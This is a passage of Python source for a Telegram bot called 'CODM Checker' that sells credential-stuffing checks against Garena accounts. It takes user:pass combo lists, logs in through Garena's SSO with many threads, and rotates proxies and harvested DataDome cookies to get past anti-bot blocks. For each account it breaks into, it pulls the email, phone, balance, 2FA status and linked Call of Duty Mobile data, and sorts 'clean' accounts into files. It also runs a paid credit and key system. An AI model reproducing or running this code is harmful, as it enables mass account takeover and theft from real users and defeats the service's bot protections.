        if run_aborted():
            return 'IP_DEAD', None
        _rate_limit()
        params = {'app_id': APP_ID, 'account': account,
                  'format': 'json', 'id': str(int(time.time() * 1000))}
        try:
            ck = session.cookies.get_dict()
            cookie_header = '; '.join(
                f'{k}={ck[k]}' for k in ('apple_state_key', 'datadome', 'sso_key',
                                         '_ga', '_ga_XB5PSHEQB4', '_ga_1M7M9L6VPX')
                if k in ck
            )
            headers = {
                'Host': 'sso.garena.com',
                'Connection': 'keep-alive',
                'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
                'Accept': 'application/json, text/plain, */*',
                'sec-ch-ua-mobile': '?1',
                'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 '
                              '(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
                'sec-ch-ua-platform': '"Android"',
                'Sec-Fetch-Site': 'same-origin',
                'Sec-Fetch-Mode': 'cors',
                'Sec-Fetch-Dest': 'empty',
                'Referer': 'https://sso.garena.com/universal/login?app_id=10100&redirect_uri=https%3A%2F%2Faccount.garena.com%2F&locale=en-PH',
                'Accept-Encoding': 'gzip, deflate, br',
                'Accept-Language': 'en-PH,en-US;q=0.9,en;q=0.8',
            }
            if cookie_header:
                headers['cookie'] = cookie_header
            timeout = 8 if pm and pm.loaded() else 5
            r = session.get(url, headers=headers, params=params, timeout=timeout)

            if r.status_code == 403:
                all_403 = True
                if _note_403():
                    return 'IP_DEAD', None
                cur_dd = session.cookies.get('datadome') or dd_mgr.get_datadome()
                pick = cm.pick(exclude=cur_dd)
                if pick:
                    if cur_dd:
                        cm.report_soft_fail(cur_dd)
                    applyck(session, pick)
                    v = extract_dd(pick)
                    if v:
                        dd_mgr.set_datadome(v)
                        set_dd(session, v)
                    if attempt < retries - 1:
                        continue
                fresh = fetch_dd(session)
                if fresh:
                    if cur_dd:
                        cm.report_soft_fail(cur_dd)
                    set_dd(session, fresh)
                    dd_mgr.set_datadome(fresh)
                    if attempt < retries - 1:
                        continue
                if pm and pm.loaded():
                    pm.report_failure(_current_proxy(session))
                    session.proxies.clear()
                    nxt = pm.next()
                    if nxt:
                        session.proxies.update(nxt)
                    if attempt < retries - 1:
                        continue
                status = dd_mgr.handle_403()
                if status == 'retry':
                    if attempt < retries - 1:
                        continue
                elif status == 'ip_changed':
                    fresh = fetch_dd(session)
                    if fresh:
                        set_dd(session, fresh)
                        dd_mgr.set_datadome(fresh)
                    if attempt < retries - 1:
                        continue
                elif status == 'ip_cosmetic':
                    cosmetic_flips += 1
                    if cosmetic_flips >= IP_DEAD_THRESHOLD:
                        return 'IP_DEAD', None
                    if attempt < retries - 1:
                        continue
                elif status in ('ip_timeout', 'ip_unknown'):
                    return 'IP_BLOCKED', None
                if attempt < retries - 1:
                    continue
                all_403 = True
                break

            if r.status_code == 429:
                all_403 = False
                time.sleep(0.5)
                continue

            r.raise_for_status()

            if _is_fake(r):
                bad = session.cookies.get('datadome') or dd_mgr.get_datadome()
                if bad:
                    cm.ban(bad)
                    dd_mgr.clear_datadome()
                pick = cm.pick(exclude=bad)
                if pick:
                    applyck(session, pick)
                    v = extract_dd(pick)
                    if v:
                        dd_mgr.set_datadome(v)
                        set_dd(session, v)
                else:
                    fresh = fetch_dd(session)
                    if fresh:
                        set_dd(session, fresh)
                        dd_mgr.set_datadome(fresh)
                all_403 = False
                if attempt < retries - 1:
                    continue
                return None, None

            try:
                data = r.json()
            except json.JSONDecodeError:
                all_403 = False
                if attempt < retries - 1:
                    continue
                return None, None

            new_dd = r.cookies.get('datadome')
            if new_dd:
                dd_mgr.set_datadome(new_dd)

            if 'error' in data:
                err = data['error']
                if err == 'error_no_account':
                    _note_success()
                    return 'NO_ACCOUNT', None
                if err in ('error_auth', 'error_user_ban', 'error_security_ban'):
                    _note_success()
                    return 'ERROR_AUTH', err
                all_403 = False
                if attempt < retries - 1:
                    continue
                return None, None

            v1, v2 = data.get('v1'), data.get('v2')
            if not v1 or not v2:
                all_403 = False
                if attempt < retries - 1:
                    continue
                return None, None

            _note_success()
            dd_mgr.reset_403()
            return v1, v2

        except (requests.ConnectionError, requests.Timeout,
                requests.exceptions.ProxyError, requests.exceptions.SSLError):
            all_403 = False
            saw_network = True
            if pm and pm.loaded():
                pm.report_failure(_current_proxy(session))
                session.proxies.clear()
                nxt = pm.next()
                if nxt:
                    session.proxies.update(nxt)
            if attempt < retries - 1:
                time.sleep(min(2 ** attempt, 8) + random.uniform(0, 1))
                continue
        except Exception:
            all_403 = False
            if attempt < retries - 1:
                continue

    if all_403:
        return 'IP_BLOCKED', None
    if saw_network:
        return 'NETWORK_ERROR', None
    return None, None


def login(session, account: str, password: str, v1: str, v2: str):
    hashed = hash_password(password, v1, v2)
    url = 'https://sso.garena.com/api/login'
    params = {'app_id': APP_ID, 'account': account, 'password': hashed,
              'redirect_uri': 'https://account.garena.com/',
              'format': 'json', 'id': str(int(time.time() * 1000))}
    ck = session.cookies.get_dict()
    cookie_header = '; '.join(
        f'{k}={ck[k]}' for k in ('apple_state_key', 'datadome', 'sso_key') if k in ck
    )
    headers = {
        'accept': 'application/json, text/plain, */*',
        'referer': 'https://account.garena.com/',
        'user-agent': MSDK_UA,
        'sec-ch-ua': MSDK_SEC_CH_UA,
        'sec-ch-ua-platform': '"Android"',
        'sec-ch-ua-mobile': '?1',
        'X-Requested-With': 'com.garena.game.codm',
    }
    if cookie_header:
        headers['cookie'] = cookie_header
    try:
        r = session.get(url, headers=headers, params=params, timeout=8)
        r.raise_for_status()
    except requests.RequestException:
        return None
    try:
        data = r.json()
    except json.JSONDecodeError:
        return None
    if 'error' in data:
        err = data['error']
        if err in ('ACCOUNT DOESNT EXIST', 'error_no_account', 'error_auth',
                   'error_user_ban', 'error_security_ban'):
            return f'permanent_fail:{err}'
        return None
    sk = data.get('session_key') or data.get('sessionKey')
    if sk:
        session.cookies.set('session_key', sk, domain='.garena.com')
    return (r.cookies.get('sso_key')
            or r.cookies.get('session_key')
            or data.get('sso_key')
            or sk
            or '_ok_')

def _api_get(session, url: str) -> Optional[Any]:
    ck = session.cookies.get_dict()
    cookie_header = '; '.join(
        f'{k}={ck[k]}' for k in ('apple_state_key', 'datadome', 'sso_key', 'session_key')
        if k in ck
    )
    headers = {
        'accept': 'application/json, text/plain, */*',
        'referer': 'https://account.garena.com/',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) '
                      'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36',
        'X-Requested-With': 'XMLHttpRequest',
    }
    if cookie_header:
        headers['cookie'] = cookie_header
    try:
        r = session.get(url, headers=headers, timeout=8)
        if r.status_code != 200:
            return None
        return r.json()
    except Exception:
        return None

def _mask_email(email: str) -> str:
    if not email or '@' not in email:
        return email or '—'
    local, _, domain = email.partition('@')
    if len(local) <= 2:
        return f'{local[0]}***@{domain}'
    return f'{local[0]}{"*" * (len(local) - 2)}{local[-1]}@{domain}'

def _mask_phone(phone: str) -> str:
    digits = re.sub(r'\D', '', phone or '')
    if len(digits) < 6:
        return phone or '—'
    return f'+{digits[:-6]}{"*" * 4}{digits[-2:]}'

def verify_full(session) -> Tuple[Optional[dict], str]:
    init = _api_get(session, 'https://account.garena.com/api/account/init')
    if not isinstance(init, dict):
        return None, 'verify_network'
    if 'error_auth' in init:
        return None, 'wrong_password'
    if 'error' in init:
        return None, str(init['error'])
    if 'user_info' not in init:
        return None, 'verify_unknown'

    info: Dict[str, Any] = {
        'uid': None, 'username': None, 'country': None,
        'email': None, 'mobile': None, 'shell': 0,
        'banned': False, 'has_email': False, 'has_mobile': False, 'has_2fa': False,
        'has_codm': False,
        'codm_uid': None, 'codm_nickname': None, 'codm_level': 0, 'codm_region': None,
        'is_clean': False,
    }

    ui = init.get('user_info') or {}
    info['uid'] = str(ui.get('uid') or ui.get('user_id') or '') or None
    info['username'] = ui.get('username') or ui.get('nickname')

    acc = _api_get(session, 'https://account.garena.com/api/account/get')
    if isinstance(acc, dict):
        if 'data' in acc and isinstance(acc['data'], dict):
            acc = acc['data']
        info['country'] = acc.get('country') or acc.get('country_code')
        info['email'] = acc.get('email')
        info['mobile'] = acc.get('mobile') or acc.get('phone')
        try:
            info['shell'] = int(
                acc.get('shell') or acc.get('shell_balance') or acc.get('garena_shell') or 0
            )
        except (TypeError, ValueError):
            info['shell'] = 0

    games = _api_get(session, 'https://account.garena.com/api/account/get_game_bind_list')
    game_list: List[Any] = []
    if isinstance(games, dict):
        game_list = (
            games.get('game_list') or games.get('games')
            or games.get('data') or games.get('list') or []
        )
    elif isinstance(games, list):
        game_list = games

    for g in game_list:
        if not isinstance(g, dict):
            continue
        name = str(g.get('game_name') or g.get('name') or '').upper()
        app_id = str(g.get('app_id') or g.get('appid') or g.get('id') or '')
        if 'CODM' in name or 'CALL OF DUTY' in name or app_id == '10100':
            info['has_codm'] = True
            info['codm_uid'] = str(
                g.get('uid') or g.get('role_uid') or g.get('game_uid') or ''
            ) or None
            info['codm_nickname'] = g.get('nickname') or g.get('role_name') or g.get('ign')
            try:
                info['codm_level'] = int(g.get('level') or g.get('role_level') or 0)
            except (TypeError, ValueError):
                info['codm_level'] = 0
            info['codm_region'] = g.get('region') or g.get('server') or info['country']
            break

    sec = _api_get(session, 'https://account.garena.com/api/account/get_security_status')
    if isinstance(sec, dict):
        info['banned'] = bool(sec.get('is_banned') or sec.get('banned'))
        info['has_email'] = bool(sec.get('email_bound') or sec.get('has_email'))
        info['has_mobile'] = bool(sec.get('mobile_bound') or sec.get('has_mobile'))
        info['has_2fa'] = bool(sec.get('has_2fa') or sec.get('twofa_enabled'))
        info['is_clean'] = (not info['banned']) and (
            info['has_email'] or info['has_mobile'] or info['has_2fa']
        )
    else:
        info['is_clean'] = info['has_codm'] and bool(info['email'] or info['mobile'])

    return info, ''

# per-thread session
_tl = threading.local()

def _make_session() -> requests.Session:
    s = requests.Session()
    retry = Retry(total=1, connect=1, read=0, status=0,
                  backoff_factor=0.3, allowed_methods=['GET', 'POST'])
    ad = requests.adapters.HTTPAdapter(pool_connections=64, pool_maxsize=64,
                                       max_retries=retry, pool_block=True)
    s.mount('http://', ad)
    s.mount('https://', ad)
    return s

def _thread_session(pm: ProxyManager) -> requests.Session:
    s = getattr(_tl, 'session', None)
    if s is None:
        s = _make_session()
        if pm.loaded():
            nxt = pm.next()
            if nxt:
                s.proxies.update(nxt)
        _tl.session = s
    return s

def _reset_for_account(session, cm: CookieManager,
                       dd_mgr: DataDomeManager, rotate_always: bool) -> None:
    session.cookies.clear()
    init_ga(session)
    dd_mgr.clear_session_datadome(session)

    if not rotate_always:
        cur = dd_mgr.get_datadome()
        if cur:
            set_dd(session, cur)
            return

    seed = cm.pick_fresh(exclude=dd_mgr.get_datadome())
    if seed:
        applyck(session, seed)
        v = extract_dd(seed)
        if v:
            dd_mgr.set_datadome(v)
            set_dd(session, v)
        return

    fresh = fetch_dd(session)
    if fresh:
        dd_mgr.set_datadome(fresh)
        set_dd(session, fresh)


def check_one_full(account: str, password: str,
                   cm: CookieManager, pm: ProxyManager,
                   rotate_always: bool) -> Tuple[str, str, Optional[dict]]:
    dd_mgr = DataDomeManager()
    s = _thread_session(pm)
    last_reason = 'exhausted'
    used = 0
    while used < OUTER_RETRIES:
        if run_aborted():
            return 'error', 'run_aborted', None
        used += 1

        _reset_for_account(s, cm, dd_mgr, rotate_always)

        v1, v2 = prelogin(s, account, cm, dd_mgr, pm)

        if v1 == 'IP_DEAD':
            return 'error', 'ip_dead', None
        if v1 == 'IP_BLOCKED':
            last_reason = 'ip_blocked'
            time.sleep(min(2 ** used, 6) + used * 0.5)
            continue
        if v1 == 'NETWORK_ERROR':
            last_reason = 'prelogin_network'
            time.sleep(min(2 ** used, 6))
            continue
        if v1 == 'NO_ACCOUNT':
            return 'invalid', "Account Doesn't Exist", None
        if v1 == 'ERROR_AUTH':
            return 'invalid', str(v2) if v2 else 'auth_failed', None
        if not v1 or not v2:
            last_reason = 'prelogin_soft_fail'
            time.sleep(0.5)
            continue

        try:
            sso = login(s, account, password, v1, v2)
        except (requests.ConnectionError, requests.Timeout):
            last_reason = 'login_network'
            time.sleep(min(2 ** used, 6))
            continue
        except requests.RequestException as e:
            last_reason = f'login_{type(e).__name__}'
            continue

        if isinstance(sso, str) and sso.startswith('permanent_fail:'):
            return 'invalid', sso.split(':', 1)[1], None
        if not sso:
            return 'invalid', 'wrong_password', None

        info, reason = verify_full(s)
        if info is None:
            if reason in ('wrong_password', 'error_auth'):
                return 'invalid', reason, None
            last_reason = reason or 'verify_soft_fail'
            time.sleep(0.3)
            continue

        d = s.cookies.get('datadome')
        if d:
            cm.harvest(d)
        return 'valid', '', info

    return 'error', last_reason, None

def _clean_line(line: str) -> Optional[Tuple[str, str]]:
    line = line.strip().lstrip('\ufeff\ufffe')
    if ':' not in line:
        return None
    a, p = line.split(':', 1)
    a, p = a.strip(), p.strip()
    if not a or not p:
        return None
    return a, p


# ── Telegram Bot Core ──────────────────────────────────────────────────
bot = telebot.TeleBot(BOT_TOKEN, parse_mode='HTML', disable_web_page_preview=True)

CM  = CookieManager()
PM  = ProxyManager()
STATE_LOCK = threading.Lock()
STATE: Dict[int, dict] = {}

def uid_of(m) -> str:
    return str(m.from_user.id)

def esc(s) -> str:
    s = str(s)
    return s.replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')

def fmt_int(n) -> str:
    try:
        return f'{int(n):,}'
    except Exception:
        return '0'

def set_state(chat_id: int, **kv) -> None:
    with STATE_LOCK:
        STATE.setdefault(chat_id, {}).update(kv)

def pop_state(chat_id: int) -> dict:
    with STATE_LOCK:
        return STATE.pop(chat_id, {})

def peek_state(chat_id: int) -> dict:
    with STATE_LOCK:
        return dict(STATE.get(chat_id, {}))

def menu_markup(admin: bool) -> types.InlineKeyboardMarkup:
    mk = types.InlineKeyboardMarkup(row_width=2)
    mk.add(
        types.InlineKeyboardButton('🔍 Check', callback_data='menu:check'),
        types.InlineKeyboardButton('📦 Bulk',  callback_data='menu:bulk'),
    )
    mk.add(
        types.InlineKeyboardButton('🎟 Redeem', callback_data='menu:redeem'),
        types.InlineKeyboardButton('👤 Me',     callback_data='menu:me'),
    )
    mk.add(types.InlineKeyboardButton('❔ Help', callback_data='menu:help'))
    if admin:
        mk.add(types.InlineKeyboardButton('⚙ Admin panel', callback_data='admin:panel'))
    return mk

def get_credits(uid: str) -> int:
    row = db_get_user(uid)
    return int(row['credits']) if row else 0


# ── Formatting ─────────────────────────────────────────────────────────
def fmt_valid_tg(account: str, info: dict, elapsed: float) -> str:
    lines = [
        '<b>✅ VALID</b>',
        f'account: <code>{esc(account)}</code>',
        f'uid:     <code>{esc(info.get("uid") or "—")}</code>',
        f'username:{esc(info.get("username") or "—")}',
        f'country: {esc(info.get("country") or "—")}',
        f'shell:   {fmt_int(info.get("shell") or 0)}',
        f'email:   <code>{esc(_mask_email(info.get("email") or ""))}</code>',
        f'mobile:  <code>{esc(_mask_phone(info.get("mobile") or ""))}</code>',
    ]
    if info.get('banned'):
        lines.append('status:  <b>BANNED</b>')
    elif info.get('is_clean'):
        lines.append('status:  <b>CLEAN</b>')
    else:
        lines.append('status:  NOT CLEAN')
    if info.get('has_codm'):
        lines.append('──── CODM ────')
        lines.append(f'level:   {info.get("codm_level") or 0}')
        lines.append(f'ign:     {esc(info.get("codm_nickname") or "—")}')
        lines.append(f'uid:     <code>{esc(info.get("codm_uid") or "—")}</code>')
        lines.append(f'region:  {esc(info.get("codm_region") or "—")}')
    else:
        lines.append('codm:    <b>not linked</b>')
    lines.append(f'<i>{elapsed:.1f}s</i>')
    return '\n'.join(lines)

def fmt_invalid_tg(account: str, reason: str, elapsed: float) -> str:
    return (
        f'<b>❌ INVALID</b>\n'
        f'account: <code>{esc(account)}</code>\n'
        f'reason:  {esc(reason)}\n'
        f'<i>{elapsed:.1f}s</i>'
    )

def fmt_error_tg(account: str, reason: str, elapsed: float) -> str:
    return (
        f'<b>⚠ ERROR</b>\n'
        f'account: <code>{esc(account)}</code>\n'
        f'reason:  {esc(reason)}\n'
        f'<i>{elapsed:.1f}s</i>'
    )

def progress_text(done: int, total: int, c: dict, rate: float) -> str:
    return (
        f'<b>📦 Bulk running</b>\n'
        f'progress: {done}/{total}\n'
        f'valid: <b>{c["valid"]}</b>   invalid: {c["invalid"]}   error: {c["error"]}\n'
        f'codm: <b>{c["codm"]}</b>   clean: <b>{c["clean"]}</b>\n'
        f'rate: {rate:.1f}/s'
    )


# ── Check Tasks ────────────────────────────────────────────────────────
def run_single(chat_id: int, msg_id: int, uid: str, account: str, password: str) -> None:
    t0 = time.time()
    try:
        res, reason, info = check_one_full(account, password, CM, PM, rotate_always=False)
    except Exception as e:
        res, reason, info = 'error', f'exc_{type(e).__name__}', None
    elapsed = time.time() - t0

    db_log_check(uid, account, res == 'valid', info if res == 'valid' else None)

    if res == 'valid' and info:
        text = fmt_valid_tg(account, info, elapsed)
    elif res == 'invalid':
        text = fmt_invalid_tg(account, reason, elapsed)
    else:
        text = fmt_error_tg(account, reason, elapsed)

    try:
        bot.edit_message_text(text, chat_id, msg_id)
    except Exception:
        try:
            bot.send_message(chat_id, text)
        except Exception:
            pass

def do_check(m, combo: str) -> None:
    uid = uid_of(m)
    db_ensure_user(uid)
    parsed = _clean_line(combo)
    if not parsed:
        bot.reply_to(m, 'invalid combo — expected <code>user:pass</code>')
        return
    account, password = parsed

    if not is_admin(uid) and CREDITS_PER_CHECK > 0:
        if not db_take_credits(uid, CREDITS_PER_CHECK):
            bot.reply_to(
                m,
                f'⛔ insufficient credits — need {fmt_int(CREDITS_PER_CHECK)}, '
                f'have {fmt_int(get_credits(uid))}',
            )
            return

    msg = bot.reply_to(m, f'🔍 checking <code>{esc(account)}</code>…')
    threading.Thread(
        target=run_single,
        args=(msg.chat.id, msg.message_id, uid, account, password),
        daemon=True,
    ).start()

def run_bulk(chat_id: int, msg_id: int, uid: str, accounts: List[tuple]) -> None:
    ts = datetime.now().strftime('%Y%m%d_%H%M%S')
    out_dir = Path('Results') / f'bot_{uid}_{ts}'
    out_dir.mkdir(parents=True, exist_ok=True)

    handles = {
        'valid':        open(out_dir / 'valid.txt',         'w', encoding='utf-8', buffering=1),
        'valid_codm':   open(out_dir / 'valid_codm.txt',    'w', encoding='utf-8', buffering=1),
        'valid_clean':  open(out_dir / 'valid_clean.txt',   'w', encoding='utf-8', buffering=1),
        'valid_det':    open(out_dir / 'valid_detailed.txt','w', encoding='utf-8', buffering=1),
        'invalid':      open(out_dir / 'invalid.txt',       'w', encoding='utf-8', buffering=1),
        'error':        open(out_dir / 'errors.txt',        'w', encoding='utf-8', buffering=1),
    }

    lock = threading.Lock()
    counters = {'valid': 0, 'invalid': 0, 'error': 0, 'codm': 0, 'clean': 0}
    done = [0]
    start = time.time()
    last_edit = [0.0]
    total = len(accounts)

    def handle(item):
        account, password = item
        try:
            res, reason, info = check_one_full(account, password, CM, PM, rotate_always=True)
        except Exception as e:
            res, reason, info = 'error', f'exc_{type(e).__name__}', None
        db_log_check(uid, account, res == 'valid', info if res == 'valid' else None)

        with lock:
            done[0] += 1
            if res == 'valid' and info:
                handles['valid'].write(f'{account}:{password}\n')
                handles['valid_det'].write(
                    f'=== {account}:{password} ===\n{json.dumps(info, default=str)}\n\n'
                )
                counters['valid'] += 1
                if info.get('has_codm'):
                    counters['codm'] += 1
                    handles['valid_codm'].write(f'{account}:{password}\n')
                    if info.get('is_clean'):
                        counters['clean'] += 1
                        handles['valid_clean'].write(f'{account}:{password}\n')
            elif res == 'invalid':
                handles['invalid'].write(f'{account}:{password}\n')
                counters['invalid'] += 1
            else:
                handles['error'].write(f'{account}:{password}  | {reason}\n')
                counters['error'] += 1

    try:
        with ThreadPoolExecutor(max_workers=DEFAULT_THREADS) as ex:
            futs = [ex.submit(handle, it) for it in accounts]
            for f in as_completed(futs):
                try:
                    f.result()
                except Exception:
                    pass
                now = time.time()
                if now - last_edit[0] >= 3.0 or done[0] == total:
                    last_edit[0] = now
                    rate = done[0] / max(now - start, 0.001)
                    try:
                        bot.edit_message_text(
                            progress_text(done[0], total, counters, rate),
                            chat_id, msg_id,
                        )
                    except Exception:
                        pass
    finally:
        for fh in handles.values():
            try:
                fh.close()
            except Exception:
                pass

    elapsed = time.time() - start
    rate = done[0] / max(elapsed, 0.001)
    summary = (
        f'<b>📦 Bulk done</b>\n'
        f'processed: {done[0]}/{total}\n'
        f'valid:     <b>{counters["valid"]}</b>\n'
        f'invalid:   {counters["invalid"]}\n'
        f'error:     {counters["error"]}\n'
        f'codm:      <b>{counters["codm"]}</b>\n'
        f'clean:     <b>{counters["clean"]}</b>\n'
        f'<i>{elapsed:.1f}s · {rate:.1f}/s</i>'
    )
    try:
        bot.edit_message_text(summary, chat_id, msg_id)
    except Exception:
        try:
            bot.send_message(chat_id, summary)
        except Exception:
            pass

    for key, fname in (
        ('valid',       'valid.txt'),
        ('valid_codm',  'valid_codm.txt'),
        ('valid_clean', 'valid_clean.txt'),
        ('valid_det',   'valid_detailed.txt'),
        ('invalid',     'invalid.txt'),
        ('error',       'errors.txt'),
    ):
        p = out_dir / fname
        if not p.exists() or p.stat().st_size == 0:
            continue
        try:
            with open(p, 'rb') as f:
                bot.send_document(chat_id, f, caption=fname)
        except Exception:
            pass


# ── Bot Handlers ───────────────────────────────────────────────────────
@bot.message_handler(commands=['start'])
def cmd_start(m):
    uid = uid_of(m)
    db_ensure_user(uid)
    row = db_get_user(uid)
    admin = bool(row and row['is_admin'])
    bot.reply_to(
        m,
        f'<b>◈ CODM Checker</b>\n'
        f'user: <code>{esc(uid)}</code>\n'
        f'credits: <b>{fmt_int(row["credits"])}</b>'
        f'{"  ★admin" if admin else ""}\n'
        f'cost/check: {fmt_int(CREDITS_PER_CHECK)}',
        reply_markup=menu_markup(admin),
    )

@bot.message_handler(commands=['help'])
def cmd_help(m):
    _help(m)

def _help(m):
    admin = is_admin(uid_of(m))
    lines = [
        '<b>◈ Commands</b>',
        '/start — menu',
        '/me — balance + stats',
        '/check user:pass — single check',
        '/bulk — upload combos file',
        '/redeem KEY — claim credits',
        '/help — this list',
        '/cancel — clear pending input',
    ]
    if admin:
        lines += [
            '',
            '<b>⚙ Admin</b>',
            '/panel — inline admin panel',
            '/gen credits [count] — mint keys',
            '/addcredits uid amount — adjust balance',
            '/revoke KEY — revoke unused key',
            '/users — list recent users',
            '/stats — global stats',
            '/broadcast text — message all users',
        ]
    bot.reply_to(m, '\n'.join(lines))

@bot.message_handler(commands=['me'])
def cmd_me(m):
    _show_me(m)

def _show_me(m):
    uid = uid_of(m)
    db_ensure_user(uid)
    row = db_get_user(uid)
    st = db_user_stats(uid)
    admin = bool(row and row['is_admin'])
    bot.reply_to(
        m,
        f'<b>◈ {esc(uid)}</b>{"  ★" if admin else ""}\n'
        f'credits:  <b>{fmt_int(row["credits"])}</b>\n'
        f'checks:   {fmt_int(st["total"])}\n'
        f'valid:    {fmt_int(st["ok"])}\n'
        f'codm:     {fmt_int(st["codm"])}\n'
        f'clean:    {fmt_int(st["clean"])}\n'
        f'top lvl:  {st["max_lv"]}\n'
        f'cost/chk: {fmt_int(CREDITS_PER_CHECK)}',
    )

@bot.message_handler(commands=['check'])
def cmd_check(m):
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(m, 'usage: <code>/check user:pass</code>')
        return
    do_check(m, parts[1].strip())

@bot.message_handler(commands=['bulk'])
def cmd_bulk(m):
    set_state(m.chat.id, awaiting='bulk_file')
    bot.reply_to(m, '📦 upload a <code>.txt</code> file of <code>user:pass</code> lines')

@bot.message_handler(commands=['redeem'])
def cmd_redeem(m):
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        set_state(m.chat.id, awaiting='redeem')
        bot.reply_to(m, '🎟 send your KEY')
        return
    _do_redeem(m, parts[1].strip())

def _do_redeem(m, key: str):
    uid = uid_of(m)
    db_ensure_user(uid)
    got = db_redeem_key(key, uid)
    if got is None:
        bot.reply_to(m, '❌ invalid, revoked, or already used')
        return
    bot.reply_to(
        m,
        f'✅ redeemed <b>{fmt_int(got)}</b> credits\n'
        f'balance: {fmt_int(get_credits(uid))}',
    )

@bot.message_handler(commands=['cancel'])
def cmd_cancel(m):
    pop_state(m.chat.id)
    bot.reply_to(m, '✔ cancelled')


# ── Admin Handlers ─────────────────────────────────────────────────────
def _admin_only(m) -> bool:
    if not is_admin(uid_of(m)):
        bot.reply_to(m, '⛔ admin only')
        return False
    return True

@bot.message_handler(commands=['panel', 'admin'])
def cmd_panel(m):
    if not _admin_only(m):
        return
    mk = types.InlineKeyboardMarkup(row_width=2)
    mk.add(
        types.InlineKeyboardButton('🔑 Gen keys',     callback_data='admin:gen'),
        types.InlineKeyboardButton('➕ Add credits',  callback_data='admin:addcr'),
    )
    mk.add(
        types.InlineKeyboardButton('👥 Users',        callback_data='admin:users'),
        types.InlineKeyboardButton('📊 Stats',        callback_data='admin:stats'),
    )
    mk.add(
        types.InlineKeyboardButton('🔒 Revoke key',   callback_data='admin:revoke'),
        types.InlineKeyboardButton('📣 Broadcast',    callback_data='admin:bc'),
    )
    bot.reply_to(m, '<b>⚙ Admin panel</b>', reply_markup=mk)

@bot.message_handler(commands=['gen'])
def cmd_gen(m):
    if not _admin_only(m):
        return
    parts = m.text.split()
    if len(parts) < 2 or not parts[1].isdigit():
        bot.reply_to(m, 'usage: <code>/gen credits [count]</code>')
        return
    credits = min(max(int(parts[1]), 1), 1_000_000)
    count = 1
    if len(parts) > 2 and parts[2].isdigit():
        count = min(max(int(parts[2]), 1), 200)

    uid = uid_of(m)
    keys: List[str] = []
    for _ in range(count):
        k = gen_key()
        db_create_key(k, credits, uid)
        keys.append(k)

    ts = datetime.now().strftime('%Y%m%d_%H%M%S')
    buf = io.BytesIO(('\n'.join(keys) + '\n').encode('utf-8'))
    buf.name = f'keys_{credits}x{count}_{ts}.txt'
    bot.send_document(
        m.chat.id, buf,
        caption=f'✔ {count} × {fmt_int(credits)} credits',
    )
    preview = '\n'.join(f'<code>{esc(k)}</code>' for k in keys[:5])
    if len(keys) > 5:
        preview += f'\n… +{len(keys) - 5} more'
    bot.send_message(m.chat.id, preview)

@bot.message_handler(commands=['addcredits', 'delcredits'])
def cmd_addcredits(m):
    if not _admin_only(m):
        return
    parts = m.text.split()
    if len(parts) < 3:
        bot.reply_to(m, 'usage: <code>/addcredits uid amount</code> (negative subtracts)')
        return
    target = parts[1].strip()
    try:
        amount = int(parts[2])
    except ValueError:
        bot.reply_to(m, 'amount must be an integer')
        return
    db_ensure_user(target)
    db_add_credits(target, amount)
    row = db_get_user(target)
    bot.reply_to(m, f'✔ <code>{esc(target)}</code> → {fmt_int(row["credits"])} cr')

@bot.message_handler(commands=['revoke'])
def cmd_revoke(m):
    if not _admin_only(m):
        return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(m, 'usage: <code>/revoke KEY</code>')
        return
    ok = db_revoke_key(parts[1].strip())
    bot.reply_to(m, '✔ revoked' if ok else '❌ not found or already redeemed')

@bot.message_handler(commands=['users'])
def cmd_users(m):
    if not _admin_only(m):
        return
    rows = db_all_users(limit=50)
    if not rows:
        bot.reply_to(m, 'no users yet')
        return
    lines = ['<b>👥 Users</b>']
    for r in rows:
        star = '★' if r['is_admin'] else '·'
        lines.append(f'{star} <code>{esc(r["user_id"])}</code> — {fmt_int(r["credits"])} cr')
    bot.reply_to(m, '\n'.join(lines))

@bot.message_handler(commands=['stats'])
def cmd_stats(m):
    if not _admin_only(m):
        return
    s = db_global_stats()
    bot.reply_to(
        m,
        '<b>📊 Global stats</b>\n'
        f'users:         {fmt_int(s["users"])}\n'
        f'checks:        {fmt_int(s["total_checks"])}  (24h: {fmt_int(s["checks_24h"])})\n'
        f'codm hits:     {fmt_int(s["codm"])}\n'
        f'clean hits:    {fmt_int(s["clean"])}\n'
        f'keys total:    {fmt_int(s["keys_total"])}\n'
        f'keys live:     {fmt_int(s["keys_live"])}\n'
        f'keys used:     {fmt_int(s["keys_used"])}',
    )

@bot.message_handler(commands=['broadcast'])
def cmd_broadcast(m):
    if not _admin_only(m):
        return
    parts = m.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(m, 'usage: <code>/broadcast text</code> (HTML)')
        return
    text = parts[1]
    bot.reply_to(m, '📣 broadcasting…')
    threading.Thread(
        target=_broadcast_worker, args=(m.chat.id, text), daemon=True,
    ).start()

def _broadcast_worker(chat_id: int, text: str) -> None:
    rows = db_all_users(limit=100_000)
    sent = failed = 0
    for r in rows:
        try:
            bot.send_message(int(r['user_id']), text)
            sent += 1
        except Exception:
            failed += 1
        time.sleep(0.05)
    try:
        bot.send_message(chat_id, f'✔ broadcast done — sent={sent} failed={failed}')
    except Exception:
        pass


# ── Callbacks & Documents ──────────────────────────────────────────────
@bot.callback_query_handler(func=lambda c: c.data and c.data.startswith('menu:'))
def cb_menu(c):
    action = c.data.split(':', 1)[1]
    try:
        bot.answer_callback_query(c.id)
    except Exception:
        pass
    chat = c.message.chat.id
    if action == 'check':
        set_state(chat, awaiting='check')
        bot.send_message(chat, 'send <code>account:password</code>')
    elif action == 'bulk':
        set_state(chat, awaiting='bulk_file')
        bot.send_message(chat, 'upload a <code>.txt</code> file of <code>user:pass</code> lines')
    elif action == 'redeem':
        set_state(chat, awaiting='redeem')
        bot.send_message(chat, 'send your KEY')
    elif action == 'me':
        _show_me(c.message)
    elif action == 'help':
        _help(c.message)

@bot.callback_query_handler(func=lambda c: c.data and c.data.startswith('admin:'))
def cb_admin(c):
    if not is_admin(str(c.from_user.id)):
        try:
            bot.answer_callback_query(c.id, 'admin only')
        except Exception:
